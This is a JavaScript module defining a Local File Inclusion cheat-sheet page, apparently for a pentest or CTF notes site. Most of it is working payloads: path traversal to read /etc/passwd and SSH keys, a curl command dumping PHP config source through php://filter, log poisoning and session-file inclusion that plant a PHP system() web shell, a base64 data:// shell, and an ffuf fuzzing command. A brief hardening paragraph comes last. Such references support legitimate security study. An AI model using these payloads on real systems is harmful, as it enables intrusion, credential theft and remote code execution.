import { h2, h3, p, cmd, code, note } from '../../lib.mjs';

export default {
  slug: 'web_attack/local_file_inclusion',
  title: 'Local File Inclusion (LFI)',
  eyebrow: 'page=../../../etc/passwd',
  lead: 'A file path built from user input lets you read — and sometimes execute — files on the server.',
  body: [
    h2('Detect & read'),
    p('Parameters like `?page=`, `?file=`, `?lang=`, `?template=` are prime candidates.'),
    code('?page=/etc/passwd\n?page=../../../../etc/passwd\n?page=....//....//....//etc/passwd   (bypass naive ../ stripping)', 'payload'),
    h3('Null byte / extension append (old PHP)'),
    code('?page=/etc/passwd%00', 'payload'),

    h2('PHP filter wrapper — grab source'),
    p('Read PHP source instead of executing it (base64 so it survives transport):'),
    code('?page=php://filter/convert.base64-encode/resource=index.php', 'payload'),
    cmd('curl -s "http://$target_ip/?page=php://filter/convert.base64-encode/resource=config.php" | base64 -d'),

    h2('LFI → RCE'),
    h3('Log poisoning'),
    p('Write PHP into a log the server will later include. Put the payload in a header you control:'),
    code('User-Agent: <?php system($_GET[0]); ?>', 'payload'),
    code('?page=/var/log/apache2/access.log&0=id', 'payload'),
    h3('PHP session files'),
    code('?page=/var/lib/php/sessions/sess_<PHPSESSID>&0=id', 'payload'),
    h3('data:// wrapper (if allow_url_include=On)'),
    code('?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==&0=id', 'payload'),
    note('Common targets to read: `/etc/passwd`, `/etc/hosts`, app config files, `~/.ssh/id_rsa`, `/proc/self/environ`, `C:\\Windows\\win.ini`.'),

    h2('Wordlists / tooling'),
    cmd('ffuf -u "http://$target_ip/?page=FUZZ" -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -t 50 -fs 0'),

    h2('Hardening (blue side)'),
    p('Map user input to a fixed allow-list of files; never pass it to filesystem/include calls. Disable `allow_url_include`, and canonicalise + verify paths stay within a base directory.'),
  ],
};
